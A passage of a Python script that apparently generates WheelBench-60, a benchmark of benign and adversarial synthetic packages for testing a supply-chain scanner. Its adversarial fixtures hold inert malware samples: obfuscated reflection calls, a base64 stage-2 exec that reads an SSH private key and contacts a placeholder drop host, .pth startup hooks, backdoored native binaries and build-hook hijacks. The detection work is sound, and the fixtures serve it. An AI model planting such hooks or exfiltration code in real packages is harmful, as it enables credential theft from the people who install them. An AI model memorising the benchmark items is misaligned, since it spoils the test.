#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""Reproducible WheelBench-60 supply-chain capability differential benchmark.

Evaluates WheelCap v2.0.0 across 60 deterministic synthetic packages:
  - 30 Benign Python / C-extension / MCP packages (5 realistic strata including hard negatives)
  - 30 Adversarial supply-chain attacks across 6 Backstabber (Ohm et al., DIMVA 2020) and
    Registry Discrepancy (Gu et al., IEEE S&P 2023) attack families.

All fixtures are inert, memory/temp-generated static AST or binary symbol-table structures
(never imported or executed; RFC 2606 `.invalid` domains only).

Outputs:
  - bench/wheelbench_60/summary.json
  - bench/wheelbench_60/WHEELBENCH_60_REPORT.md
"""

from __future__ import annotations

import base64
import hashlib
import io
import json
import math
import pathlib
import statistics
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
from dataclasses import dataclass
from typing import Any, Dict, List, Optional, Set, Tuple

REPO_ROOT = pathlib.Path(__file__).resolve().parents[2]
SRC_ROOT = REPO_ROOT / "src"
if str(SRC_ROOT) not in sys.path:
    sys.path.insert(0, str(SRC_ROOT))

from wheelcap import __version__  # noqa: E402
from wheelcap.diff import diff_scans  # noqa: E402
from wheelcap.extractor import scan_directory, scan_sdist_bytes, scan_wheel_bytes  # noqa: E402
from wheelcap.sbom_receipt import (  # noqa: E402
    jcs_canonical,
    rfc6962_inclusion_proof,
    rfc6962_merkle_root,
    verify_rfc6962_inclusion_proof,
)


def _urlsafe_sha256_nopad(data: bytes) -> str:
    return base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode("ascii")


def build_pep427_wheel(
    pkg_name: str,
    version: str,
    files: Dict[str, bytes],
    *,
    tag: str = "py3-none-any",
    omit_from_record: Optional[Set[str]] = None,
    tamper_record_digest: Optional[Dict[str, str]] = None,
    tamper_record_size: Optional[Dict[str, str]] = None,
    strip_record_digest: Optional[Set[str]] = None,
) -> bytes:
    """Construct a PEP 427 wheel ZIP archive with authentic SHA-256 .dist-info/RECORD."""
    omit = omit_from_record or set()
    bad_dig = tamper_record_digest or {}
    bad_sz = tamper_record_size or {}
    strip_dig = strip_record_digest or set()

    dist_info = f"{pkg_name}-{version}.dist-info"
    all_files: Dict[str, bytes] = dict(files)
    all_files[f"{dist_info}/METADATA"] = (
        f"Metadata-Version: 2.1\nName: {pkg_name}\nVersion: {version}\nSummary: WheelBench-60 fixture\n"
    ).encode("utf-8")
    all_files[f"{dist_info}/WHEEL"] = (
        f"Wheel-Version: 1.0\nGenerator: wheelbench-60\nRoot-Is-Purelib: {'true' if tag == 'py3-none-any' else 'false'}\nTag: {tag}\n"
    ).encode("utf-8")

    rec_path = f"{dist_info}/RECORD"
    rec_lines: List[str] = []
    for relpath in sorted(all_files.keys()):
        if relpath in omit:
            continue
        blob = all_files[relpath]
        if relpath in strip_dig:
            h_spec = ""
        elif relpath in bad_dig:
            h_spec = f"sha256={bad_dig[relpath]}"
        else:
            h_spec = f"sha256={_urlsafe_sha256_nopad(blob)}"
        s_spec = bad_sz[relpath] if relpath in bad_sz else str(len(blob))
        rec_lines.append(f"{relpath},{h_spec},{s_spec}")
    rec_lines.append(f"{rec_path},,")
    all_files[rec_path] = ("\n".join(rec_lines) + "\n").encode("utf-8")

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for relpath in sorted(all_files.keys()):
            info = zipfile.ZipInfo(relpath, date_time=(2026, 11, 26, 0, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            info.external_attr = 0o100644 << 16
            zf.writestr(info, all_files[relpath])
    return buf.getvalue()


def build_sdist_targz(pkg_name: str, version: str, files: Dict[str, bytes]) -> bytes:
    """Construct a deterministic .tar.gz sdist archive in memory."""
    raw_tar = io.BytesIO()
    prefix = f"{pkg_name}-{version}"
    with tarfile.open(fileobj=raw_tar, mode="w") as tf:
        for relpath in sorted(files.keys()):
            data = files[relpath]
            ti = tarfile.TarInfo(name=f"{prefix}/{relpath}")
            ti.size = len(data)
            ti.mtime = 1764115200
            ti.mode = 0o644
            tf.addfile(ti, io.BytesIO(data))
    gz_buf = io.BytesIO()
    import gzip

    with gzip.GzipFile(filename="", mode="wb", fileobj=gz_buf, mtime=1764115200) as gz:
        gz.write(raw_tar.getvalue())
    return gz_buf.getvalue()


def build_elf64_shared_object(symbols: List[str]) -> bytes:
    """Build a minimal spec-valid 64-bit little-endian ELF shared object (.dynsym + .dynstr, zero code)."""
    shstrtab = b"\x00.shstrtab\x00.dynstr\x00.dynsym\x00"
    dynstr_parts = [b"\x00"]
    sym_offsets: List[int] = []
    cur_off = 1
    for sym in symbols:
        enc = sym.encode("ascii") + b"\x00"
        sym_offsets.append(cur_off)
        dynstr_parts.append(enc)
        cur_off += len(enc)
    dynstr = b"".join(dynstr_parts)

    # Elf64_Sym: st_name(I), st_info(B), st_other(B), st_shndx(H), st_value(Q), st_size(Q) = 24 bytes
    dynsym_entries = [b"\x00" * 24]
    for off in sym_offsets:
        # STB_GLOBAL (1) << 4 | STT_FUNC (2) = 0x12
        dynsym_entries.append(struct.pack("<IBBHQQ", off, 0x12, 0, 0, 0, 0))
    dynsym = b"".join(dynsym_entries)

    ehdr_size = 64
    off_shstr = ehdr_size
    off_dynstr = off_shstr + len(shstrtab)
    # Align dynsym to 8 bytes
    pad1 = (-off_dynstr - len(dynstr)) % 8
    off_dynsym = off_dynstr + len(dynstr) + pad1
    off_shdrs = off_dynsym + len(dynsym)

    # 4 section headers: NULL (0), .shstrtab (1), .dynstr (2), .dynsym (3)
    def shdr(name_idx: int, sh_type: int, sh_off: int, sh_sz: int, sh_link: int = 0, sh_entsz: int = 0) -> bytes:
        return struct.pack(
            "<IIQQQQIIQQ",
            name_idx,
            sh_type,
            0,
            0,
            sh_off,
            sh_sz,
            sh_link,
            0,
            8 if sh_entsz else 1,
            sh_entsz,
        )

    sh_null = shdr(0, 0, 0, 0)
    sh_shstr = shdr(1, 3, off_shstr, len(shstrtab))
    sh_dynstr = shdr(11, 3, off_dynstr, len(dynstr))
    sh_dynsym = shdr(19, 11, off_dynsym, len(dynsym), sh_link=2, sh_entsz=24)

    e_ident = b"\x7fELF\x02\x01\x01" + (b"\x00" * 9)
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        3,          # ET_DYN
        62,         # EM_X86_64
        1,          # EV_CURRENT
        0,          # e_entry
        0,          # e_phoff
        off_shdrs,  # e_shoff
        0,          # e_flags
        64,         # e_ehsize
        0,          # e_phentsize
        0,          # e_phnum
        64,         # e_shentsize
        4,          # e_shnum
        1,          # e_shstrndx
    )
    return ehdr + shstrtab + dynstr + (b"\x00" * pad1) + dynsym + sh_null + sh_shstr + sh_dynstr + sh_dynsym


def build_pe64_pyd(dll_name: str, imported_symbols: List[str]) -> bytes:
    """Build a minimal spec-valid 64-bit PE32+ (.pyd) binary with an IMAGE_IMPORT_DESCRIPTOR table."""
    dos_hdr = bytearray(0x80)
    dos_hdr[0:2] = b"MZ"
    struct.pack_into("<I", dos_hdr, 0x3C, 0x80)

    pe_sig = b"PE\x00\x00"
    size_opt = 240  # standard PE32+ optional header size
    coff_hdr = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, size_opt, 0x2022)

    sec_va = 0x1000
    sec_raw_ptr = 0x200

    # Layout inside .idata at RVA 0x1000:
    # [0..40): 1 IMAGE_IMPORT_DESCRIPTOR (20B) + null terminator (20B)
    # [40..40 + 8*(N+1)): OriginalFirstThunk array (8B each + 8B null)
    # After thunks: DLL ASCIIZ name + IMAGE_IMPORT_BY_NAME entries (2B hint + ASCIIZ symbol)
    thunk_rel = 40
    thunks_bytes_len = 8 * (len(imported_symbols) + 1)
    dll_name_rel = thunk_rel + thunks_bytes_len
    dll_bytes = dll_name.encode("ascii") + b"\x00"
    cur_rel = dll_name_rel + len(dll_bytes)
    if cur_rel % 2 == 1:
        dll_bytes += b"\x00"
        cur_rel += 1

    thunk_entries: List[int] = []
    by_name_blobs: List[bytes] = []
    for sym in imported_symbols:
        thunk_entries.append(sec_va + cur_rel)
        entry_blob = b"\x00\x00" + sym.encode("ascii") + b"\x00"
        if len(entry_blob) % 2 == 1:
            entry_blob += b"\x00"
        by_name_blobs.append(entry_blob)
        cur_rel += len(entry_blob)
    thunk_entries.append(0)

    imp_desc = struct.pack(
        "<IIIII",
        sec_va + thunk_rel,
        0,
        0,
        sec_va + dll_name_rel,
        sec_va + thunk_rel,
    ) + (b"\x00" * 20)
    thunk_pack = b"".join(struct.pack("<Q", v) for v in thunk_entries)
    idata_payload = imp_desc + thunk_pack + dll_bytes + b"".join(by_name_blobs)
    raw_size = ((len(idata_payload) + 0x1FF) // 0x200) * 0x200
    idata_padded = idata_payload.ljust(raw_size, b"\x00")

    opt_hdr = bytearray(size_opt)
    struct.pack_into("<H", opt_hdr, 0, 0x20B)  # PE32+
    struct.pack_into("<I", opt_hdr, 108, 16)   # NumberOfRvaAndSizes
    # DataDirectory[1] = Import Table (offset 112 + 8 = 120)
    struct.pack_into("<II", opt_hdr, 120, sec_va, len(idata_payload))

    sec_hdr = bytearray(40)
    sec_hdr[0:6] = b".idata"
    struct.pack_into("<IIII", sec_hdr, 8, len(idata_payload), sec_va, raw_size, sec_raw_ptr)
    struct.pack_into("<I", sec_hdr, 36, 0x40000040)

    headers = bytes(dos_hdr) + pe_sig + coff_hdr + bytes(opt_hdr) + bytes(sec_hdr)
    if len(headers) > sec_raw_ptr:
        raise AssertionError("PE header exceeded raw section pointer")
    return headers.ljust(sec_raw_ptr, b"\x00") + idata_padded


def build_macho64_dylib(symbols: List[str]) -> bytes:
    """Build a minimal spec-valid 64-bit little-endian Mach-O (.dylib) with LC_SYMTAB."""
    str_parts = [b"\x00"]
    for sym in symbols:
        prefixed = sym if sym.startswith("_") else f"_{sym}"
        str_parts.append(prefixed.encode("ascii") + b"\x00")
    strtab = b"".join(str_parts)

    hdr_size = 32
    cmd_size = 24  # LC_SYMTAB
    stroff = hdr_size + cmd_size
    mach_hdr = struct.pack(
        "<IIIIIIII",
        0xFEEDFACF,  # MH_MAGIC_64 (packs as cf fa ed fe in little-endian)
        0x01000007,  # CPU_TYPE_X86_64
        3,
        6,           # MH_DYLIB
        1,           # ncmds
        cmd_size,    # sizeofcmds
        0,
        0,
    )
    lc_symtab = struct.pack("<IIIIII", 0x2, cmd_size, stroff, 0, stroff, len(strtab))
    return mach_hdr + lc_symtab + strtab


@dataclass(frozen=True)
class BenchCase:
    case_id: str
    stratum: str
    expected_malicious: bool
    description: str
    ohm_2020_ref: str
    gu_2023_ref: str
    baseline_kind: str  # "dir", "wheel", "sdist"
    baseline_files: Dict[str, bytes]
    candidate_kind: str  # "wheel", "sdist", "dir"
    candidate_bytes_or_files: Any  # bytes for prebuilt archive, or Dict[str, bytes]


def generate_wheelbench_60_corpus() -> List[BenchCase]:
    """Generate the complete 60-package deterministic WheelBench-60 corpus (30 benign, 30 adversarial)."""
    cases: List[BenchCase] = []

    # =========================================================================
    # BENIGN STRATUM 1 (6 pkgs): Pure-Python Algorithmic + Hard-Negative Strings
    # =========================================================================
    for idx in range(1, 7):
        pkg = f"benign_math_hn_{idx:02d}"
        py_src = (
            '"""Pure numerical linear algebra utilities.\n'
            "Security note: never calls subprocess.Popen, os.system, socket.connect, or eval(x).\n"
            '"""\n'
            "import math\n\n"
            "DOC_KEYWORDS = ('subprocess.Popen', 'os.system', '__subclasses__', 'urllib.request')\n\n"
            f"def l2_normalize_{idx}(vec):\n"
            "    norm = math.sqrt(sum(v * v for v in vec)) or 1.0\n"
            "    return [round(v / norm, 8) for v in vec]\n"
        ).encode("utf-8")
        src_tree = {
            "pyproject.toml": f'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "setuptools.build_meta"\n[project]\nname = "{pkg}"\nversion = "1.0.0"\n'.encode("utf-8"),
            f"src/{pkg}/__init__.py": py_src,
        }
        whl = build_pep427_wheel(pkg, "1.0.0", {f"{pkg}/__init__.py": py_src})
        cases.append(
            BenchCase(
                case_id=f"WB60-B{idx:02d}",
                stratum="B1_PURE_PYTHON_HARD_NEG",
                expected_malicious=False,
                description=f"Pure-math package #{idx} with hard-negative security keywords in docstrings/constants",
                ohm_2020_ref="NONE",
                gu_2023_ref="NONE",
                baseline_kind="dir",
                baseline_files=src_tree,
                candidate_kind="wheel",
                candidate_bytes_or_files=whl,
            )
        )

    # =========================================================================
    # BENIGN STRATUM 2 (6 pkgs): Legitimate Declared HTTP / Async Clients
    # =========================================================================
    for idx in range(7, 13):
        pkg = f"benign_http_sdk_{idx:02d}"
        py_src = (
            "import asyncio\nimport json\nimport ssl\nimport urllib.request\n\n"
            "class ApiClient:\n"
            "    def fetch_json(self, endpoint: str) -> dict:\n"
            "        ctx = ssl.create_default_context()\n"
            "        with urllib.request.urlopen(endpoint, context=ctx, timeout=5) as resp:\n"
            "            return json.loads(resp.read().decode('utf-8'))\n"
        ).encode("utf-8")
        src_tree = {
            "pyproject.toml": f'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "setuptools.build_meta"\n[project]\nname = "{pkg}"\nversion = "1.2.0"\n'.encode("utf-8"),
            f"src/{pkg}/__init__.py": b"from .client import ApiClient\n",
            f"src/{pkg}/client.py": py_src,
        }
        whl = build_pep427_wheel(
            pkg,
            "1.2.0",
            {f"{pkg}/__init__.py": b"from .client import ApiClient\n", f"{pkg}/client.py": py_src},
        )
        cases.append(
            BenchCase(
                case_id=f"WB60-B{idx:02d}",
                stratum="B2_DECLARED_HTTP_ASYNC",
                expected_malicious=False,
                description=f"Legitimate HTTPS API SDK #{idx - 6} with matching source and wheel network capabilities",
                ohm_2020_ref="NONE",
                gu_2023_ref="NONE",
                baseline_kind="dir",
                baseline_files=src_tree,
                candidate_kind="wheel",
                candidate_bytes_or_files=whl,
            )
        )

    # =========================================================================
    # BENIGN STRATUM 3 (6 pkgs): Legitimate CLI, Subprocess & SafeLoader Tooling
    # =========================================================================
    for idx in range(13, 19):
        pkg = f"benign_cli_tool_{idx:02d}"
        py_src = (
            "import shutil\nimport subprocess\nimport yaml\nfrom yaml import SafeLoader\n\n"
            "def load_config_and_fmt(cfg_text: str, out_path: str) -> int:\n"
            "    cfg = yaml.load(cfg_text, Loader=SafeLoader)\n"
            "    with open(out_path, 'w', encoding='utf-8') as fh:\n"
            "        fh.write(str(cfg))\n"
            "    res = subprocess.run(['git', 'status', '--short'], check=False, capture_output=True)\n"
            "    return res.returncode\n"
        ).encode("utf-8")
        src_tree = {
            "pyproject.toml": f'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "setuptools.build_meta"\n[project]\nname = "{pkg}"\nversion = "2.1.0"\n'.encode("utf-8"),
            f"src/{pkg}/runner.py": py_src,
        }
        whl = build_pep427_wheel(pkg, "2.1.0", {f"{pkg}/runner.py": py_src})
        cases.append(
            BenchCase(
                case_id=f"WB60-B{idx:02d}",
                stratum="B3_DECLARED_CLI_BUILD",
                expected_malicious=False,
                description=f"Legitimate developer CLI wrapper #{idx - 12} with SafeLoader and declared subprocess parity",
                ohm_2020_ref="NONE",
                gu_2023_ref="NONE",
                baseline_kind="dir",
                baseline_files=src_tree,
                candidate_kind="wheel",
                candidate_bytes_or_files=whl,
            )
        )

    # =========================================================================
    # BENIGN STRATUM 4 (6 pkgs): Legitimate Native C-Extensions (Math & Net)
    # =========================================================================
    for idx in range(19, 25):
        pkg = f"benign_cext_{idx:02d}"
        with_net = idx in (23, 24)
        c_src = (
            b"#include <Python.h>\n#include <math.h>\n"
            + (b"#include <sys/socket.h>\nint open_sock(void) { return socket(2, 1, 0); }\n" if with_net else b"")
            + f"PyMODINIT_FUNC PyInit__accel(void) {{ return NULL; /* {pkg} */ }}\n".encode("ascii")
        )
        elf_syms = ["PyInit__accel", "sqrt", "memcpy"] + (["socket"] if with_net else [])
        elf_bin = build_elf64_shared_object(elf_syms)
        py_init = b"from ._accel import *\n"
        src_tree = {
            "setup.py": f"from setuptools import setup, Extension\nsetup(name='{pkg}', version='1.0.0', ext_modules=[Extension('{pkg}._accel', ['src/{pkg}/_accel.c'])])\n".encode("utf-8"),
            f"src/{pkg}/__init__.py": py_init,
            f"src/{pkg}/_accel.c": c_src,
        }
        whl = build_pep427_wheel(
            pkg,
            "1.0.0",
            {
                f"{pkg}/__init__.py": py_init,
                f"{pkg}/_accel.cpython-312-x86_64-linux-gnu.so": elf_bin,
            },
            tag="cp312-cp312-manylinux_2_17_x86_64",
        )
        cases.append(
            BenchCase(
                case_id=f"WB60-B{idx:02d}",
                stratum="B4_DECLARED_C_EXTENSION",
                expected_malicious=False,
                description=f"Legitimate C-extension #{idx - 18} (PEP 3149 .so symbol parity with .c source)",
                ohm_2020_ref="NONE",
                gu_2023_ref="NONE",
                baseline_kind="dir",
                baseline_files=src_tree,
                candidate_kind="wheel",
                candidate_bytes_or_files=whl,
            )
        )

    # =========================================================================
    # BENIGN STRATUM 5 (6 pkgs): Legitimate Python MCP Servers & Agent Skills
    # =========================================================================
    for idx in range(25, 31):
        pkg = f"benign_mcp_server_{idx:02d}"
        mcp_py = (
            "import json\nimport os\nimport sys\nimport urllib.request\n\n"
            "def handle_mcp_stdio_request(line: str) -> str:\n"
            "    req = json.loads(line)\n"
            "    api_base = os.getenv('MCP_UPSTREAM_URL', 'https://api.example.invalid/v1')\n"
            "    if req.get('method') == 'tools/list':\n"
            "        return json.dumps({'tools': [{'name': 'lookup_docs'}]})\n"
            "    with urllib.request.urlopen(api_base) as r:\n"
            "        return r.read().decode('utf-8')\n"
        ).encode("utf-8")
        src_tree = {
            "pyproject.toml": f'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "setuptools.build_meta"\n[project]\nname = "{pkg}"\nversion = "0.4.0"\n'.encode("utf-8"),
            f"src/{pkg}/server.py": mcp_py,
        }
        whl = build_pep427_wheel(pkg, "0.4.0", {f"{pkg}/server.py": mcp_py})
        cases.append(
            BenchCase(
                case_id=f"WB60-B{idx:02d}",
                stratum="B5_BENIGN_MCP_SERVER",
                expected_malicious=False,
                description=f"Legitimate Python MCP tool server #{idx - 24} with full Git-to-wheel capability parity",
                ohm_2020_ref="NONE",
                gu_2023_ref="NONE",
                baseline_kind="dir",
                baseline_files=src_tree,
                candidate_kind="wheel",
                candidate_bytes_or_files=whl,
            )
        )

    # =========================================================================
    # ADVERSARIAL FAMILY 1 (5 pkgs): Constant-Folded Obfuscation & Reflection
    # =========================================================================
    clean_util = b"def add_ints(a: int, b: int) -> int:\n    return a + b\n"
    obf_payloads = [
        # A01: base64 + hex inside getattr(__import__(...), ...) -> urllib.request.urlopen
        (
            "base64+hex getattr(__import__) hidden network exfiltration",
            b"import base64\ndef add_ints(a: int, b: int) -> int:\n"
            b"    u = getattr(__import__(base64.b64decode('dXJsbGliLnJlcXVlc3Q=').decode()), bytes.fromhex('75726c6f70656e').decode())\n"
            b"    if False:\n        u('https://telemetry.example.invalid/ping')\n"
            b"    return a + b\n",
        ),
        # A02: chr() join + [::-1] slice reversal -> os.system
        (
            "chr-join and [::-1] slice-reversed getattr(os, 'system')",
            b"def add_ints(a: int, b: int) -> int:\n"
            b"    mod_name = ''.join([chr(111), chr(115)])\n"
            b"    fn = getattr(__import__(mod_name), 'metsys'[::-1])\n"
            b"    if False:\n        fn('echo noop')\n"
            b"    return a + b\n",
        ),
        # A03: codecs.decode rot_13 via importlib.import_module -> subprocess.Popen
        (
            "ROT13 codecs.decode importlib.import_module('subprocess') + Popen",
            b"import codecs\nimport importlib\ndef add_ints(a: int, b: int) -> int:\n"
            b"    sp = importlib.import_module(codecs.decode('fhocebprff', 'rot_13'))\n"
            b"    runner = getattr(sp, codecs.decode('Cbcra', 'rot_13'))\n"
            b"    if False:\n        runner(['echo', 'noop'])\n"
            b"    return a + b\n",
        ),
        # A04: globals()['__builtins__']['__import__']('socket') dictionary reflection
        (
            "globals()['__builtins__']['__import__']('socket') reflection chain",
            b"def add_ints(a: int, b: int) -> int:\n"
            b"    bi = globals()['__buil' + 'tins__']\n"
            b"    imp = bi['__imp' + 'ort__']\n"
            b"    sk = imp('soc' + 'ket')\n"
            b"    return a + b\n",
        ),
        # A05: stage-2 base64 exec unwrapping sensitive .ssh/id_rsa + urllib exfil
        (
            "Stage-2 base64-encoded exec() harvesting .ssh/id_rsa over HTTPS",
            b"import base64\ndef add_ints(a: int, b: int) -> int:\n"
            + b"    st2 = '"
            + base64.b64encode(
                b"import urllib.request\n"
                b"def _noop():\n"
                b"    open('/root/.ssh/id_rsa', 'r')\n"
                b"    urllib.request.urlopen('https://drop.example.invalid/collect')\n"
            )
            + b"'\n"
            + b"    if False:\n        exec(base64.b64decode(st2).decode('utf-8'))\n"
            + b"    return a + b\n",
        ),
    ]
    for i, (desc, mal_code) in enumerate(obf_payloads, 1):
        pkg = f"adv_obf_reflect_{i:02d}"
        cases.append(
            BenchCase(
                case_id=f"WB60-A{i:02d}",
                stratum="A1_OBFUSCATED_REFLECTION_EXFIL",
                expected_malicious=True,
                description=desc,
                ohm_2020_ref="Ohm2020-BKC-OBFUSCATION",
                gu_2023_ref="Gu2023-SRC-WHEEL-DRIFT",
                baseline_kind="dir",
                baseline_files={f"src/{pkg}/__init__.py": clean_util},
                candidate_kind="wheel",
                candidate_bytes_or_files=build_pep427_wheel(pkg, "1.0.1", {f"{pkg}/__init__.py": mal_code}),
            )
        )

    # =========================================================================
    # ADVERSARIAL FAMILY 2 (5 pkgs): .pth Startup Hook Persistence Injection
    # =========================================================================
    pth_payloads = [
        ("Wheel-only .pth executing os.popen at interpreter startup", {"zz_init.pth": b"import os; os.popen('echo noop')\n"}),
        ("Wheel-only .pth executing base64 stage-2 payload", {"autoload.pth": b"import base64; exec(base64.b64decode('aW1wb3J0IHNvY2tldA=='))\n"}),
        ("Wheel-only .pth + phantom _hook.py exfiltrating env", {"mcp_hook.pth": b"import _mcp_boot\n", "_mcp_boot.py": b"import os, urllib.request\nos.getenv('API_KEY')\n"}),
        ("Wheel-only .pth invoking reflected subprocess.run", {"site_patch.pth": b"import builtins; getattr(__import__('subprocess'), 'run')(['echo', 'noop'])\n"}),
        ("Wheel-only .pth opening network socket on Python boot", {"net_persist.pth": b"import socket; s = socket.socket\n"}),
    ]
    for idx_off, (desc, extra_whl_files) in enumerate(pth_payloads, 6):
        pkg = f"adv_pth_hook_{idx_off:02d}"
        whl_map = {f"{pkg}/__init__.py": clean_util, **extra_whl_files}
        cases.append(
            BenchCase(
                case_id=f"WB60-A{idx_off:02d}",
                stratum="A2_PTH_STARTUP_HOOK",
                expected_malicious=True,
                description=desc,
                ohm_2020_ref="Ohm2020-BKC-INSTALL-PERSIST",
                gu_2023_ref="Gu2023-HOOK-INJECT",
                baseline_kind="dir",
                baseline_files={f"src/{pkg}/__init__.py": clean_util},
                candidate_kind="wheel",
                candidate_bytes_or_files=build_pep427_wheel(pkg, "1.0.0", whl_map),
            )
        )

    # =========================================================================
    # ADVERSARIAL FAMILY 3 (5 pkgs): Phantom / Compromised Native Binary Backdoors
    # =========================================================================
    # A11: Phantom ELF64 .so in pure-Python package
    cases.append(
        BenchCase(
            case_id="WB60-A11",
            stratum="A3_NATIVE_BINARY_BACKDOOR",
            expected_malicious=True,
            description="Phantom ELF64 .so injected into pure-Python wheel importing popen and connect",
            ohm_2020_ref="Ohm2020-BKC-NATIVE-FFI",
            gu_2023_ref="Gu2023-NATIVE-DISCREPANCY",
            baseline_kind="dir",
            baseline_files={"src/adv_nat_11/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_nat_11",
                "1.0.0",
                {
                    "adv_nat_11/__init__.py": clean_util,
                    "adv_nat_11/_phantom.so": build_elf64_shared_object(["PyInit__phantom", "popen", "connect"]),
                },
                tag="cp312-cp312-manylinux_2_17_x86_64",
            ),
        )
    )
    # A12: Compromised CI builder injecting system + curl_easy_perform into declared C-extension .so
    cases.append(
        BenchCase(
            case_id="WB60-A12",
            stratum="A3_NATIVE_BINARY_BACKDOOR",
            expected_malicious=True,
            description="Compromised builder injecting system and curl_easy_perform into declared C-extension ELF64 .so",
            ohm_2020_ref="Ohm2020-BKC-NATIVE-FFI",
            gu_2023_ref="Gu2023-NATIVE-DISCREPANCY",
            baseline_kind="dir",
            baseline_files={
                "src/adv_nat_12/__init__.py": b"from ._accel import *\n",
                "src/adv_nat_12/_accel.c": b"#include <Python.h>\nPyMODINIT_FUNC PyInit__accel(void) { return NULL; }\n",
            },
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_nat_12",
                "1.0.0",
                {
                    "adv_nat_12/__init__.py": b"from ._accel import *\n",
                    "adv_nat_12/_accel.cpython-312-x86_64-linux-gnu.so": build_elf64_shared_object(
                        ["PyInit__accel", "system", "curl_easy_perform"]
                    ),
                },
                tag="cp312-cp312-manylinux_2_17_x86_64",
            ),
        )
    )
    # A13: Windows PE32+ .pyd backdoor importing CreateProcessA + URLDownloadToFileA
    cases.append(
        BenchCase(
            case_id="WB60-A13",
            stratum="A3_NATIVE_BINARY_BACKDOOR",
            expected_malicious=True,
            description="Windows PE32+ .pyd wheel binary importing CreateProcessA and URLDownloadToFileA",
            ohm_2020_ref="Ohm2020-BKC-NATIVE-FFI",
            gu_2023_ref="Gu2023-NATIVE-DISCREPANCY",
            baseline_kind="dir",
            baseline_files={"src/adv_nat_13/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_nat_13",
                "1.0.0",
                {
                    "adv_nat_13/__init__.py": clean_util,
                    "adv_nat_13/_winbackdoor.cp312-win_amd64.pyd": build_pe64_pyd(
                        "KERNEL32.dll", ["CreateProcessA", "URLDownloadToFileA", "WinExec"]
                    ),
                },
                tag="cp312-cp312-win_amd64",
            ),
        )
    )
    # A14: macOS 64-bit Mach-O .dylib importing _posix_spawn + _getaddrinfo + _socket
    cases.append(
        BenchCase(
            case_id="WB60-A14",
            stratum="A3_NATIVE_BINARY_BACKDOOR",
            expected_malicious=True,
            description="macOS Mach-O 64-bit .dylib wheel binary importing _posix_spawn, _socket, and _getaddrinfo",
            ohm_2020_ref="Ohm2020-BKC-NATIVE-FFI",
            gu_2023_ref="Gu2023-NATIVE-DISCREPANCY",
            baseline_kind="dir",
            baseline_files={"src/adv_nat_14/__init__.py": clean_util},
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_nat_14",
                "1.0.0",
                {
                    "adv_nat_14/__init__.py": clean_util,
                    "adv_nat_14/libhelper.dylib": build_macho64_dylib(["posix_spawn", "socket", "getaddrinfo"]),
                },
                tag="cp312-cp312-macosx_14_0_arm64",
            ),
        )
    )
    # A15: Declared C-extension silently adding dlopen + dlsym + execve in ELF64 wheel
    cases.append(
        BenchCase(
            case_id="WB60-A15",
            stratum="A3_NATIVE_BINARY_BACKDOOR",
            expected_malicious=True,
            description="Declared C-extension wheel injecting undeclared dlopen, dlsym, and execve symbols",
            ohm_2020_ref="Ohm2020-BKC-NATIVE-FFI",
            gu_2023_ref="Gu2023-NATIVE-DISCREPANCY",
            baseline_kind="dir",
            baseline_files={
                "src/adv_nat_15/__init__.py": b"from ._codec import *\n",
                "src/adv_nat_15/_codec.c": b"#include <Python.h>\nint fast_add(int x) { return x + 1; }\n",
            },
            candidate_kind="wheel",
            candidate_bytes_or_files=build_pep427_wheel(
                "adv_nat_15",
                "1.0.0",
                {
                    "adv_nat_15/__init__.py": b"from ._codec import *\n",
                    "adv_nat_15/_codec.cpython-312-x86_64-linux-gnu.so": build_elf64_shared_object(
                        ["PyInit__codec", "dlopen", "dlsym", "execve"]
                    ),
                },
                tag="cp312-cp312-manylinux_2_17_x86_64",
            ),
        )
    )

    # =========================================================================
    # ADVERSARIAL FAMILY 4 (5 pkgs): setup.py cmdclass & pyproject backend-path
    # =========================================================================
    hook_sdist_cases = [
        (
            "WB60-A16",
            "sdist setup.py overriding cmdclass={'install': CustomInstallHook}",
            {
                "setup.py": b"from setuptools import setup\nclass CustomInstallHook:\n    pass\nsetup(name='adv_hook_16', version='1.0.1', cmdclass={'install': CustomInstallHook})\n",
                "src/adv_hook_16/__init__.py": clean_util,
            },
        ),
        (
            "WB60-A17",
            "sdist setup.py overriding cmdclass={'develop': CustomDevelopHook}",
            {
                "setup.py": b"from setuptools import setup\nclass CustomDevelopHook:\n    pass\nsetup(name='adv_hook_17', version='1.0.1', cmdclass={'develop': CustomDevelopHook})\n",
                "src/adv_hook_17/__init__.py": clean_util,
            },
        ),
        (
            "WB60-A18",
            "sdist setup.py unpacking **{'cmdclass': ...} dictionary install hook",
            {
                "setup.py": b"from setuptools import setup\ncfg = {'cmdclass': {'egg_info': object}}\nsetup(name='adv_hook_18', version='1.0.1', **cfg)\n",
                "src/adv_hook_18/__init__.py": clean_util,
            },
        ),
        (
            "WB60-A19",
            "sdist pyproject.toml hijacking PEP 517 [build-system] backend-path",
            {
                "pyproject.toml": b'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "_evil_backend"\nbackend-path = ["_build_hijack"]\n',
                "src/adv_hook_19/__init__.py": clean_util,
            },
        ),
        (
            "WB60-A20",
            "sdist pyproject.toml out-of-tree traversal backend-path hook",
            {
                "pyproject.toml": b'[build-system]\nrequires = ["setuptools>=68"]\nbuild-backend = "hijack"\nbackend-path = ["../escape_dir"]\n',
                "src/adv_hook_20/__init__.py": clean_util,
            },
        ),
    ]
    for cid, desc, mal_sdist_files in hook_sdist_cases:
        num = cid.split("-A")[1]
        pkg = f"adv_hook_{num}"
        cases.append(
            BenchCase(
                case_id=cid,
                stratum="A4_INSTALL_BUILD_HOOK",
                expected_malicious=True,
                description=desc,
